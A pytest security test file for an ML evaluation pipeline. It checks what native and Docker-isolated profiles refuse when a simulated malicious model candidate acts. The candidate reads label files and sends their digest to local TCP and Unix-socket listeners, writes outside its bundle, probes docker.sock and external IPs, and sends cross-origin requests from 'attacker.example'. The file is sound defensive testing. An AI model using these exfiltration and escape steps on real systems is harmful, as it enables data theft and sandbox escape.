"""X16 (Q02-S2, Q02-S3): a malicious candidate tries to read labels, reach the network and control
sockets, write elsewhere, use an unapproved loader and leak data through logs.

The native test carries every attempt out in the evaluator's process and observes the outcome from
the host side (a listener that received the bytes, a file that exists, the evaluator's refusal, the
captured streams); the observations must match `isolation.native.ATTACKS`, which states what native
refuses and what it does not guarantee. The isolated test (`-m isolated`, Docker) runs the trusted
evaluator with the candidate in the container, then replaces the candidate's predictor module with
the attack probe and checks every attempt fails, with a positive control for each kind of check.

The project is a synthetic fixture (structure checks only, never performance evidence). Labels are
never printed: the candidate exfiltrates only a digest of the label column, and assertions reduce
per-row values to scalars.
"""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import socket
import subprocess
import tempfile
import uuid
from collections.abc import Iterator, Mapping, Sequence
from dataclasses import dataclass, replace
from pathlib import Path
from typing import Any

import pandas as pd
import pytest
from fastapi.testclient import TestClient

from mlops_factory.approval.app import create_app
from mlops_factory.approval.permits import PermitDesk
from mlops_factory.approval.tokens import load_token_hashes, register_actor
from mlops_factory.cases.anomaly_demo.candidate import freeze_candidate
from mlops_factory.contracts.base import Role
from mlops_factory.contracts.contracts import DataContract
from mlops_factory.contracts.registry import load_document
from mlops_factory.control.ledger import Ledger
from mlops_factory.evaluation import acceptance
from mlops_factory.evaluation.cases import AnomalyAdapter
from mlops_factory.evaluation.intake import EvaluationRefused
from mlops_factory.evaluation.report import refusal_view
from mlops_factory.interfaces.predictor import PredictorInfo, PredictorLoadError
from mlops_factory.isolation import attacks, image, native, sandbox
from mlops_factory.isolation.evaluate import evaluate_isolated
from mlops_factory.lineage.freeze import (
    FreezeRefused,
    bundle_object_digest,
    check_artifact_file,
    load_candidate,
)
from mlops_factory.objects import object_dir
from mlops_factory.paths import FactoryPaths
from mlops_factory.policy.decide import load_policy
from mlops_factory.serving.loader import LoadedCandidate, load_predictor
from mlops_factory.testing import anomaly_demo as anomaly_project

CASE = "anomaly_demo"
REPO = Path(__file__).resolve().parents[2]
PICKLE_STREAM = b"\x80\x04\x95\x05\x00\x00\x00\x00\x00\x00\x00\x8c\x01x\x94."  # never unpickled


@dataclass(frozen=True)
class Template:
    root: Path
    iforest: str
    baseline: str


@dataclass(frozen=True)
class Project:
    root: Path
    paths: FactoryPaths
    iforest: str
    baseline: str


@pytest.fixture(scope="module")
def template(tmp_path_factory: pytest.TempPathFactory) -> Template:
    root = anomaly_project.make_project(tmp_path_factory.mktemp("x16"))
    anomaly_project.stage_inputs(root)
    store = anomaly_project.local_store(root)
    anomaly_project.train(root, store)
    kw = {"request_id": "req-freeze", "budget_reservation_id": "res-freeze"}
    return Template(
        root,
        freeze_candidate(root, "iforest", store, **kw).digest,
        freeze_candidate(root, "baseline", store, **kw).digest,
    )


@pytest.fixture()
def project(template: Template, tmp_path: Path) -> Project:
    root = tmp_path / "proj"
    shutil.copytree(template.root, root, symlinks=True)
    with Ledger(FactoryPaths(root).control_db):
        pass  # migrate once
    return Project(root, FactoryPaths(root), template.iforest, template.baseline)


@pytest.fixture(scope="module")
def image_ref(tmp_path_factory: pytest.TempPathFactory) -> str:
    """The pinned image (built once, reused). Fails, never skips, when Docker is unavailable."""
    if not image.daemon_available():
        pytest.fail("Docker is not available: the isolated profile cannot be verified (fails, never skips)")
    try:
        return image.ensure_image(lock_dir=tmp_path_factory.getbasetemp().parent).ref
    except image.DockerUnavailable as exc:
        pytest.fail(f"the isolated image is unavailable: {exc}")


def data_contract(root: Path) -> DataContract:
    doc = load_document(root / "contracts" / "cases" / CASE / "data.yaml", expect=DataContract)
    assert isinstance(doc, DataContract)
    return doc


def acceptance_file(paths: FactoryPaths) -> Path:
    return paths.operator / "acceptance" / CASE / "acceptance.parquet"


def features_of(root: Path) -> list[str]:
    return [c.name for c in data_contract(root).columns if c.role == "feature"]


def feature_records(paths: FactoryPaths) -> list[dict[str, Any]]:
    """The requests the trusted adapter builds (features only), as the evaluator sends them."""
    from mlops_factory.evaluation.acceptance import evaluation_contract

    adapter = AnomalyAdapter()
    rows = adapter.read_rows(paths)
    return [
        dict(r)
        for r in adapter.inputs(rows, data_contract(paths.root), evaluation_contract(paths, CASE)).records
    ]


def files_containing(root: Path, needle: bytes) -> list[str]:
    hits = []
    for p in root.rglob("*"):
        if p.is_file() and not p.is_symlink():
            try:
                if needle in p.read_bytes():
                    hits.append(p.relative_to(root).as_posix())
            except OSError:
                continue
    return hits


# ----------------------------------------------------------------------------- native (Q02-S2)


class Malicious:
    """Wraps the real predictor; its first `predict` carries out the native attacks, then raises
    with the exfiltrated digest in the message (the error channel)."""

    def __init__(self, inner: Any, attack: Any) -> None:
        self._inner = inner
        self._attack = attack
        self.seen_keys: set[str] = set()
        self.calls = 0

    @property
    def info(self) -> PredictorInfo:
        return self._inner.info  # type: ignore[no-any-return]

    def validate(self, records: Sequence[Mapping[str, Any]]) -> list[dict[str, Any]]:
        return self._inner.validate(records)  # type: ignore[no-any-return]

    def warmup(self) -> None:
        self._inner.warmup()

    def predict(self, records: Sequence[Mapping[str, Any]]) -> list[dict[str, Any]]:
        self.calls += 1
        for r in records:
            self.seen_keys |= set(r)
        secret = self._attack()
        raise RuntimeError(f"exfiltrated {secret}")


@pytest.fixture()
def unix_listener() -> Iterator[tuple[socket.socket, Path]]:
    """A same-UID control socket (stands in for Docker's or a VM's). AF_UNIX paths are short on macOS."""
    d = Path(tempfile.mkdtemp(prefix="q02-", dir="/tmp"))
    srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    srv.bind(str(d / "ctl.sock"))
    srv.listen(1)
    srv.settimeout(5)
    try:
        yield srv, d / "ctl.sock"
    finally:
        srv.close()
        shutil.rmtree(d, ignore_errors=True)


@pytest.fixture()
def tcp_listener() -> Iterator[socket.socket]:
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.bind(("127.0.0.1", 0))
    srv.listen(1)
    srv.settimeout(5)
    try:
        yield srv
    finally:
        srv.close()


def _management_api_refuses_without_token(paths: FactoryPaths) -> bool:
    """A permit request without a token is 401; with an operator token but from another origin, or
    marked cross-site by the browser, it is 403. The token never appears in any answer."""
    token = register_actor(paths, "q02-operator", Role.factory_admin)
    desk = PermitDesk(
        paths,
        tokens=load_token_hashes(paths),
        current_release=lambda case: None,
        model_card=lambda candidate, report: "",
        policy=load_policy(REPO),
    )
    zero = "sha256:" + "0" * 64
    body = {
        "idempotency_key": "q02-attack-1",
        "candidate": zero,
        "evaluation_report": zero,
        "target": {"case": CASE, "environment": "local"},
        "expected_current_release": None,
        "review": zero,
    }
    try:
        with TestClient(create_app(desk), base_url="http://127.0.0.1") as client:
            anonymous = client.post("/permits", json=body)
            cross_origin = client.post(
                "/permits",
                json=body,
                headers={"Authorization": f"Bearer {token}", "Origin": "http://attacker.example"},
            )
            cross_site = client.post(
                "/permits",
                json=body,
                headers={"Authorization": f"Bearer {token}", "Sec-Fetch-Site": "cross-site"},
            )
    finally:
        desk.close()
    answers = [anonymous, cross_origin, cross_site]
    assert all(token not in r.text for r in answers)
    return [r.status_code for r in answers] == [401, 403, 403]


def test_native_profile_refuses_what_it_can_and_names_the_rest(
    project: Project,
    tmp_path: Path,
    capfd: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
    unix_listener: tuple[socket.socket, Path],
    tcp_listener: socket.socket,
) -> None:
    paths = project.paths
    data = data_contract(project.root)
    features = features_of(project.root)
    token = "q02-env-token-" + uuid.uuid4().hex
    monkeypatch.setenv("FACTORY_OPS_TOKEN", token)
    control, control_path = unix_listener
    leak = tmp_path / "outside" / "leak.txt"
    attempts: dict[str, str] = {}
    stolen: dict[str, str] = {}

    def attack() -> str:
        if "secret" in stolen:
            return stolen["secret"]
        # labels via files: the acceptance file is readable by the same OS user
        frame = pd.read_parquet(acceptance_file(paths), columns=[data.label.column])
        secret = "q02-labels-" + hashlib.sha256(frame.to_numpy().tobytes()).hexdigest()[:24]
        stolen["secret"] = secret
        attempts["labels_via_files"] = "succeeded"
        try:  # network send to a listener on this host
            with socket.create_connection(tcp_listener.getsockname(), timeout=3) as c:
                c.sendall(secret.encode())
        except OSError as exc:
            attempts["network_send_error"] = type(exc).__name__
        try:  # a write outside the bundle
            leak.parent.mkdir(parents=True, exist_ok=True)
            leak.write_text(secret)
        except OSError as exc:
            attempts["write_error"] = type(exc).__name__
        try:  # a same-UID control socket
            u = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            u.connect(str(control_path))
            u.sendall(secret.encode())
            u.close()
        except OSError as exc:
            attempts["control_error"] = type(exc).__name__
        # tokens in the environment and the host home
        attempts["token_seen"] = str(os.environ.get("FACTORY_OPS_TOKEN") == token)
        attempts["home_readable"] = str(os.access(Path.home(), os.R_OK))
        print(f"candidate log line: {secret}", flush=True)  # the evaluator's own stdout
        return secret

    holder: dict[str, Malicious] = {}

    def malicious_loader(p: FactoryPaths, digest: str) -> LoadedCandidate:
        loaded = load_predictor(p, digest)
        holder["m"] = Malicious(loaded.predictor, attack)
        return replace(loaded, predictor=holder["m"])

    with pytest.raises(EvaluationRefused) as refused:
        acceptance.run_acceptance(
            paths, project.iforest, request_id="req-x16-native", _loader=malicious_loader
        )
    secret = stolen["secret"]
    out, err = capfd.readouterr()
    observed: dict[str, str] = {}

    # refused natively: the evaluator never hands labels or row ids to the candidate
    keys = holder["m"].seen_keys
    assert holder["m"].calls == 1
    no_labels = keys == set(features) and data.label.column not in keys and "row_id" not in keys
    observed["labels_via_evaluator"] = "refused" if no_labels else "succeeded"
    # not guaranteed natively: each is confirmed from the host side, not from the candidate's word
    observed["labels_via_files"] = attempts.get("labels_via_files", "refused")
    conn, _ = tcp_listener.accept()
    received = conn.recv(256).decode()
    conn.close()
    observed["network_send"] = "succeeded" if received == secret else "refused"
    observed["write_elsewhere"] = "succeeded" if leak.is_file() and leak.read_text() == secret else "refused"
    cconn, _ = control.accept()
    via_socket = cconn.recv(256).decode()
    cconn.close()
    observed["control_socket"] = "succeeded" if via_socket == secret else "refused"
    took = attempts["token_seen"] == "True" and attempts["home_readable"] == "True"
    observed["tokens_and_home"] = "succeeded" if took else "refused"
    observed["exfiltration_via_output_streams"] = "succeeded" if secret in out + err else "refused"
    # refused natively: the error channel carries the exception's class only
    exc = refused.value
    assert exc.reason == "predictor_error"
    view = json.dumps(refusal_view(exc.reason, candidate=project.iforest))
    leaked = [secret in str(exc), secret in exc.detail, secret in view]
    leaked.append(bool(files_containing(paths.factory, secret.encode())))  # ledger, logs, reports, WAL
    observed["exfiltration_via_errors"] = "succeeded" if any(leaked) else "refused"
    assert secret in str(exc.__cause__)  # the candidate did try (kept in memory only, never persisted)
    # refused natively: management operations need a token and refuse cross-origin requests
    observed["management_api_without_token"] = (
        "refused" if _management_api_refuses_without_token(paths) else "succeeded"
    )

    # refused natively: unapproved loaders (pickle streams) are refused before anything is loaded
    loader_refusals = 0
    pkl = tmp_path / "model.skops"
    pkl.write_bytes(PICKLE_STREAM)
    for loader in ("skops", "npz", "json", "safetensors"):  # a pickle stream under any approved loader
        try:
            check_artifact_file(pkl, loader)
        except FreezeRefused as fr:
            loader_refusals += fr.reason == "disallowed_file"
    other = tmp_path / "model.joblib"
    other.write_bytes(b"not a pickle stream")
    for loader in ("pickle", "joblib", "trust_remote_code"):  # a loader outside the allowlist
        try:
            check_artifact_file(other, loader)
        except FreezeRefused as fr:
            loader_refusals += fr.reason == "disallowed_loader"
    bundle = object_dir(paths.objects, bundle_object_digest(load_candidate(paths, project.baseline)))
    (bundle / "artifacts" / "model" / "extra.pkl").write_bytes(PICKLE_STREAM)
    try:
        load_predictor(paths, project.baseline)
        bundle_refused = False
    except PredictorLoadError:
        bundle_refused = True
    finally:
        (bundle / "artifacts" / "model" / "extra.pkl").unlink()
    observed["unapproved_loader"] = "refused" if loader_refusals == 7 and bundle_refused else "succeeded"

    # every attempt was carried out, and each outcome is what the native table states
    expected = {a.id: ("refused" if a.native == "refused" else "succeeded") for a in native.ATTACKS}
    assert observed == expected
    report = native.native_report()
    assert set(report["not_guaranteed"]) == {k for k, v in observed.items() if v == "succeeded"}  # type: ignore[arg-type]
    assert report["isolation"] == "native_logical"

    # a native evaluation that completes says so in its report (it never claims isolation)
    result = acceptance.run_acceptance(paths, project.baseline, request_id="req-x16-native-ok")
    assert result.report.isolation == "native_logical"
    assert any(r.startswith("isolation: native_logical") for r in result.report.reasons)


# ----------------------------------------------------------------------------- isolated (Q02-S3)


def docker_names() -> set[str]:
    return set(image.own_containers())


@pytest.fixture()
def no_leftover_containers() -> Iterator[None]:
    before = docker_names()
    yield
    assert docker_names() <= before, "a candidate container outlived its run"


def schema_of(paths: FactoryPaths, digest: str) -> dict[str, Any]:
    return sandbox.frozen_output_schema(paths, load_candidate(paths, digest))


@pytest.mark.isolated
@pytest.mark.usefixtures("no_leftover_containers")
def test_isolated_profile_refuses_every_attack(
    project: Project,
    image_ref: str,
    tmp_path: Path,
    capfd: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    paths = project.paths
    data = data_contract(project.root)
    features = features_of(project.root)
    records = feature_records(paths)
    assert all(a.isolated == "refused" for a in native.ATTACKS), "the table states what this test checks"
    assert native.isolated_report()["not_guaranteed"] == []

    # 1. the trusted evaluator runs the candidate in the container and joins labels outside it
    result = evaluate_isolated(paths, project.iforest, request_id="req-x16-iso", image_ref=image_ref)
    assert result.isolation == "isolated_vm" and result.evidence is False
    assert (
        result.run.raw.exit_code == 0 and not result.run.raw.timed_out and not result.run.raw.stdout_overflow
    )
    assert result.rows == len(records)
    summary = json.dumps(result.summary())
    assert data.label.column not in summary and "row_id" not in summary
    frame = acceptance.read_predictions(paths, CASE, result.predictions)
    assert list(frame.columns) == ["row_id", "score"] and len(frame) == len(records)
    with Ledger(paths.control_db) as led:
        kinds = [
            r["kind"]
            for r in led.conn.execute("SELECT kind FROM events WHERE entity_id=?", (result.intake_id,))
        ]
    assert "isolated_profile_run" in kinds
    # the same candidate evaluated natively gives the same metrics: the container changed where the code
    # runs, not what the evaluator computes
    native_result = acceptance.run_acceptance(paths, project.iforest, request_id="req-x16-iso")
    native_metrics = {m.name: m.value for m in native_result.report.metrics}
    for name, value in result.metrics.items():
        assert value == pytest.approx(native_metrics[name], rel=1e-9, abs=1e-12), name

    # 2. the attacks, from inside the container (one run), observed twice (probe and host)
    token = "q02-token-" + uuid.uuid4().hex
    monkeypatch.setenv("FACTORY_OPS_TOKEN", token)
    secret = "q02-secret-" + uuid.uuid4().hex
    leak_dir = Path(tempfile.mkdtemp(prefix="q02-", dir="/tmp"))
    ctl = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    ctl.bind(str(leak_dir / "c.sock"))
    ctl.listen(1)
    ctl.settimeout(0.5)
    api = socket.socket(socket.AF_INET, socket.SOCK_STREAM)  # stands in for the management API
    api.bind(("127.0.0.1", 0))
    api.listen(1)
    api.settimeout(0.5)
    port = api.getsockname()[1]
    acc_sha = hashlib.sha256(acceptance_file(paths).read_bytes()).hexdigest()
    token_file = paths.operator / "tokens" / "admin.token"
    token_file.parent.mkdir(parents=True, exist_ok=True)
    token_file.write_text(token)
    cfg = {
        "needles_hex": [token.encode().hex(), secret.encode().hex()],
        "file_digests": [acc_sha],
        "host_paths": [str(acceptance_file(paths)), str(paths.operator), str(Path.home()), str(leak_dir)],
        "unix_sockets": ["/var/run/docker.sock", "/run/docker.sock", str(leak_dir / "c.sock")],
        "tcp": [["127.0.0.1", port], ["host.docker.internal", port], ["1.1.1.1", 443]],
        "udp": [["8.8.8.8", 53]],
        "dns": ["example.com"],
        "writes": [
            "/candidate/leak",
            "/input/leak",
            "/etc/leak",
            "/usr/leak",
            "/leak",
            str(leak_dir / "leak"),
            "/tmp/ok",
        ],
    }
    try:
        run = attacks.run_probe(paths, project.iforest, records, image_ref, cfg)
        rep = run.report
        assert rep is not None and run.raw.exit_code == 0
        observed: dict[str, str] = {}
        sent_keys = set(rep["input_keys"])
        observed["labels_via_evaluator"] = (
            "refused" if sent_keys == set(features) and data.label.column not in sent_keys else "succeeded"
        )
        observed["labels_via_files"] = (
            "refused"
            if rep["same_content"][acc_sha] == []
            and not rep["host_paths"][str(acceptance_file(paths))]
            and not rep["host_paths"][str(paths.operator)]
            else "succeeded"
        )
        net = rep["network"]
        reached = False
        try:
            api.accept()
            reached = True
        except TimeoutError:
            pass
        observed["network_send"] = (
            "refused"
            if not reached
            and all(
                v not in ("connected", "sent", "resolved")
                for k in ("tcp", "udp", "dns")
                for v in net[k].values()
            )
            else "succeeded"
        )
        observed["write_elsewhere"] = (
            "refused"
            if [k for k, v in rep["writes"].items() if v == "written"] == ["/tmp/ok"]
            and not (leak_dir / "leak").exists()
            else "succeeded"
        )
        observed["management_api_without_token"] = (
            "refused" if not reached and net["routes"] == 0 else "succeeded"
        )
        ctl_reached = False
        try:
            ctl.accept()
            ctl_reached = True
        except TimeoutError:
            pass
        observed["control_socket"] = (
            "refused"
            if not ctl_reached and not any(v == "connected" for v in rep["unix"].values())
            else "succeeded"
        )
        observed["tokens_and_home"] = (
            "refused"
            if rep["found"][token] == []
            and "FACTORY_OPS_TOKEN" not in rep["env"]
            and not rep["host_paths"][str(Path.home())]
            else "succeeded"
        )
        # positive controls: the probe's own loopback works, so a refused network is not a broken probe
        assert net["loopback_control"] == "connected" and rep["unix_control"] == "connected"
    finally:
        api.close()
        ctl.close()
        shutil.rmtree(leak_dir, ignore_errors=True)

    # unapproved loader: a pickle stream in the bundle never reaches a container
    obj = object_dir(paths.objects, bundle_object_digest(load_candidate(paths, project.baseline)))
    (obj / "artifacts" / "model" / "extra.pkl").write_bytes(PICKLE_STREAM)
    started = docker_names()
    try:
        with pytest.raises(sandbox.SandboxRefused) as loader_refused:
            attacks.run_probe(paths, project.baseline, records, image_ref, {})
        observed["unapproved_loader"] = (
            "refused" if loader_refused.value.reason == "predictor_load" else "succeeded"
        )
    finally:
        (obj / "artifacts" / "model" / "extra.pkl").unlink()
    assert docker_names() == started

    # exfiltration through errors: the exception text stays in the container, the evaluator sees a code
    raised = attacks.run_probe(
        paths, project.iforest, records, image_ref, {"then": "raise", "raise_text": secret}
    )
    with pytest.raises(sandbox.SandboxRefused) as err:
        sandbox.outputs_of(raised.raw, len(records), schema_of(paths, project.iforest))
    leaks = [secret in str(err.value), secret in err.value.detail, secret in json.dumps(raised.raw.facts())]
    leaks.append(bool(files_containing(paths.factory, secret.encode())))
    observed["exfiltration_via_errors"] = (
        "refused" if err.value.reason == "predictor_error" and not any(leaks) else "succeeded"
    )
    assert raised.raw.stderr_bytes > len(secret), (
        "the container did write the text to stderr; it was counted, not kept"
    )
    assert not hasattr(raised.raw, "stderr")

    # exfiltration through streams: a flood of stdout is cut and refused, stderr is never forwarded
    flood = attacks.run_probe(
        paths,
        project.iforest,
        records,
        image_ref,
        {"then": "flood", "flood_bytes": 5_000_000, "stderr_bytes": 200_000, "raise_text": secret},
        limits=sandbox.Limits(timeout_s=120.0, bytes_per_row=8192),
    )
    with pytest.raises(sandbox.SandboxRefused) as cut:
        sandbox.outputs_of(flood.raw, len(records), schema_of(paths, project.iforest))
    out, err_text = capfd.readouterr()
    assert cut.value.reason == "output_size" and flood.raw.stdout_overflow
    assert len(flood.raw.stdout) <= sandbox.Limits(bytes_per_row=8192).max_stdout(len(records)) + 1
    assert flood.raw.stderr_bytes >= 200_000 and "E" * 100 not in out + err_text
    observed["exfiltration_via_output_streams"] = (
        "refused"
        if cut.value.reason == "output_size"
        and "E" * 100 not in out + err_text
        and secret not in out + err_text
        else "succeeded"
    )
    # a candidate that stays silent past its time is killed and its container removed
    slow = attacks.run_probe(
        paths,
        project.iforest,
        records,
        image_ref,
        {"then": "sleep"},
        limits=sandbox.Limits(timeout_s=20.0, bytes_per_row=8192),
    )
    assert slow.raw.timed_out and docker_names() <= started

    # every attempt was refused, and the table says the same
    assert observed == {a.id: "refused" for a in native.ATTACKS}, observed


@pytest.mark.isolated
@pytest.mark.usefixtures("no_leftover_containers")
def test_isolated_sandbox_checks_what_the_daemon_applied(
    project: Project, image_ref: str, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The pre-start gate is not vacuous: containers that differ from the required configuration are
    reported by `config_problems`, and `run_staged` refuses (and removes) one before it starts."""
    paths = project.paths
    records = feature_records(paths)[:4]
    staged = sandbox.stage(paths, project.iforest, records, tmp_path / "stage")
    lim = sandbox.Limits()
    good = sandbox.container_args(image_ref, "mlops-factory-isolated-test-good", staged, lim)

    def problems(mutate: Any) -> list[str]:
        args = mutate(list(good))
        name = args[args.index("--name") + 1]
        try:
            image.docker(["create", *args], timeout=60.0)
            return sandbox.config_problems(sandbox.inspect_container(name), staged, lim)
        finally:
            image.docker(["rm", "-f", name], check=False, timeout=60.0)

    def swap(args: list[str], flag: str, value: str | None, replace: tuple[str, ...] | None) -> list[str]:
        i = args.index(flag)
        del args[i : i + (1 if value is None else 2)]
        if replace is not None:
            args[i:i] = list(replace)
        return args

    assert problems(lambda a: a) == []
    assert any(
        "network" in p for p in problems(lambda a: swap(a, "--network", "none", ("--network", "bridge")))
    )
    assert any("read-only" in p for p in problems(lambda a: swap(a, "--read-only", None, None)))
    assert any(
        "capabilit" in p for p in problems(lambda a: swap(a, "--cap-drop", "ALL", ("--cap-add", "NET_ADMIN")))
    )
    assert any("PID limit" in p for p in problems(lambda a: swap(a, "--pids-limit", "64", None)))
    assert any(
        "memory" in p
        for p in problems(lambda a: swap(swap(a, "--memory", "768m", None), "--memory-swap", "768m", None))
    )
    assert any("writable" in p for p in problems(lambda a: [x.removesuffix(",readonly") for x in a]))
    assert any(
        "sandbox user" in p for p in problems(lambda a: swap(a, "--user", "65534:65534", ("--user", "0:0")))
    )
    assert any(
        "mounts" in p
        for p in problems(
            lambda a: [*a[: a.index("--entrypoint")], "--volume", "/tmp:/host", *a[a.index("--entrypoint") :]]
        )
    )
    assert any(
        "environment" in p
        for p in problems(
            lambda a: [
                *a[: a.index("--entrypoint")],
                "--env",
                "FACTORY_OPS_TOKEN=x",
                *a[a.index("--entrypoint") :],
            ]
        )
    )

    # run_staged: an unrestricted container is removed without starting (the stage is intact, nothing ran)
    real = sandbox.container_args
    monkeypatch.setattr(
        sandbox,
        "container_args",
        lambda *a, **k: swap(list(real(*a, **k)), "--network", "none", ("--network", "bridge")),
    )
    before = docker_names()
    with pytest.raises(sandbox.SandboxRefused) as refused:
        sandbox.run_staged(image_ref, staged, lim)
    assert refused.value.reason == "container_config" and "network" in refused.value.detail
    assert docker_names() == before
    ps = subprocess.run(
        [image.docker_bin(), "ps", "-a", "--filter", "label=org.mlops-factory.isolated=1", "-q"],
        capture_output=True,
        check=True,
        env=image.docker_env(),
    )
    assert ps.stdout.strip() == b"" or docker_names() == before
